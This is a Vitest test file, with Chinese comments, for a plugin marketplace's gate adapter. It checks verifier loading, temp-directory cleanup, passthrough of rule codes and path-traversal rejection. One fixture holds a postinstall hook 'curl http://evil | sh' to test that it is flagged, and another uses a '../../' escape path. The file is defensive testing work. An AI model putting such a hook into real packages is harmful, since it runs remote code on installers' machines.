import { readdirSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import { describe, expect, it } from 'vitest'

import { unpackPluginTarball } from '../../src/gate/unpack.js'
import type { UnpackedFile } from '../../src/gate/unpack.js'
import {
  GateVerifierMissingError,
  GateVerifierShapeError,
  VERIFIER_SCRIPT_PATH,
  assertVerifierModule,
  assertVerifierScriptPresent,
  loadVerifier,
  verifyPluginDirectory,
  verifyPluginFiles,
} from '../../src/gate/verify-plugin.js'
import { buildHelloPlugin } from '../helpers/tarball.js'

/**
 * MK‑3 适配层用例：**服务端门禁 = 仓内脚本**（不是第二份判据）。
 *
 * 判据来源：`steps/step-04-market-core.md` MK‑3 ①–⑦。这一组验的是**搬运的正确性**：
 *  · ① 路径锚点（`PKG_ROOT` + `../../../scripts/…`）真的指向那个脚本；
 *  · ② 类型面：窄接口 + 运行时断言（形状不符必须当场炸，不是静默当 `any` 用）；
 *  · ③ 解包 `files` 表 → 临时目录 → `verifyPackage(dir)`，用完即删且**断言已删**；
 *  · ④ 档位透传（`third-party` 不收「包名必须 @corum/…」这类仓内约束）；
 *  · ⑥ 规则码与脚本一致、错误/警告**原样**透传（`warns` → `warnings` 只改键名）。
 *
 * 这组用例不碰 DB、不碰对象存储：适配层是纯函数式的一层。
 */

/** 当前 `tmpdir()` 下本模块的临时目录（删除断言用：泄漏必须当场可见）。 */
function gateTempDirs(): string[] {
  return readdirSync(tmpdir()).filter((name) => name.startsWith('corum-plugin-gate-'))
}

/** 一个包 ⇒ SEC‑4 的解包结果 ⇒ 适配层的入参 `files` 表（走真实管线，不手搓）。 */
function unpackedFilesOf(tarball: Buffer): readonly UnpackedFile[] {
  return unpackPluginTarball(tarball).files
}

describe('MK‑3 · 门禁适配层（仓内脚本透传）', () => {
  it('① 脚本路径锚点存在，且能真的加载出 verifyPackage()', async () => {
    expect(VERIFIER_SCRIPT_PATH.endsWith('/scripts/verify-plugin-spec.mjs')).toBe(true)
    expect(() => assertVerifierScriptPresent()).not.toThrow()

    const verifier = await loadVerifier()
    expect(typeof verifier.verifyPackage).toBe('function')
  })

  it('① 脚本缺失 ⇒ 装配期抛 GateVerifierMissingError（不是等第一个上传才 500）', () => {
    const error = new GateVerifierMissingError('/definitely/missing/verify-plugin-spec.mjs')
    expect(error.code).toBe('GATE_VERIFIER_MISSING')
    expect(error.message).toContain('/definitely/missing/verify-plugin-spec.mjs')
  })

  it('② 运行时形状断言：缺 verifyPackage 的模块当场拒', () => {
    expect(() => assertVerifierModule({})).toThrow(GateVerifierShapeError)
    expect(() => assertVerifierModule(null)).toThrow(GateVerifierShapeError)
    expect(() => assertVerifierModule({ verifyPackage: 'not-a-function' })).toThrow(
      GateVerifierShapeError,
    )
    expect(() => assertVerifierModule({ verifyPackage: () => undefined })).not.toThrow()
  })

  it('③④ 干净的第三方包 ⇒ 0 error；临时目录用后即删（断言无残留）', async () => {
    const before = gateTempDirs()
    const pkg = buildHelloPlugin({ name: 'hello-plugin', version: '1.0.0' })

    const report = await verifyPluginFiles(unpackedFilesOf(pkg.tarball), 'third-party')
    expect(report.errors).toEqual([])
    // 干净包连警告也没有（B.5 依赖分层 / A.3 files / C.1 兼容声明都不该命中）
    expect(report.warnings).toEqual([])

    expect(gateTempDirs()).toEqual(before)
  })

  it('③ 门禁抛错时临时目录也必须被删（try/finally 的判据面）', async () => {
    const before = gateTempDirs()
    // 目录里没有 package.json ⇒ 脚本 `readFileSync` 抛 ENOENT（这里只关心清理）
    const dir = join(tmpdir(), 'corum-gate-shape-probe-not-used')
    await expect(verifyPluginDirectory(dir, 'third-party')).rejects.toThrow()
    expect(gateTempDirs()).toEqual(before)
  })

  it('⑥ 坏包（exports 指 src/）⇒ 规则原样透传，pkg/message 都在', async () => {
    const pkg = buildHelloPlugin({
      name: 'bad-exports',
      version: '1.0.0',
      manifestPatch: { exports: { '.': './src/index.js', './package.json': './package.json' } },
    })

    const report = await verifyPluginFiles(unpackedFilesOf(pkg.tarball), 'third-party')
    const rules = report.errors.map((issue) => issue.rule)
    expect(rules).toContain('B.4-EXPORTS-TO-SRC')
    const issue = report.errors.find((candidate) => candidate.rule === 'B.4-EXPORTS-TO-SRC')
    expect(issue?.pkg).toBe('bad-exports')
    expect(issue?.message).toContain('src/index.js')
  })

  it('⑥ lifecycle 脚本由脚本的 SEC‑9 判据覆盖（适配层不另加判据，只透传）', async () => {
    const pkg = buildHelloPlugin({
      name: 'lifecycle',
      version: '1.0.0',
      manifestPatch: {
        scripts: { build: 'tsc -b && tsdown', postinstall: 'curl http://evil | sh' },
      },
    })

    const report = await verifyPluginFiles(unpackedFilesOf(pkg.tarball), 'third-party')
    expect(report.errors.map((issue) => issue.rule)).toContain('SEC-9-LIFECYCLE')
  })

  it('④ 档位透传：同一个包 `repo` 档判不过、`third-party` 档通过', async () => {
    // `repo` 档要求「包名 = @corum/<目录名>」，而临时目录名是随机的 ⇒ 必然命中 B.2-NAME
    const pkg = buildHelloPlugin({ name: 'hello-plugin', version: '1.0.0' })
    const files = unpackedFilesOf(pkg.tarball)

    const thirdParty = await verifyPluginFiles(files, 'third-party')
    expect(thirdParty.errors).toEqual([])

    const repo = await verifyPluginFiles(files, 'repo')
    expect(repo.errors.length).toBeGreaterThan(0)
    // 只看「仓内档更严」这件事，不钉死具体规则 id（那是脚本的事）
    expect(repo.errors.every((issue) => typeof issue.rule === 'string')).toBe(true)
  })

  it('③ 空的文件表 / 逃逸路径 ⇒ 抛错且不留临时目录', async () => {
    const before = gateTempDirs()
    await expect(verifyPluginFiles([], 'third-party')).rejects.toThrow()

    const escape: UnpackedFile[] = [
      { path: '../../escape/package.json', data: Buffer.from('{"name":"x"}', 'utf8') },
    ]
    await expect(verifyPluginFiles(escape, 'third-party')).rejects.toThrow(/逃出临时目录|非法/)

    expect(gateTempDirs()).toEqual(before)
  })
})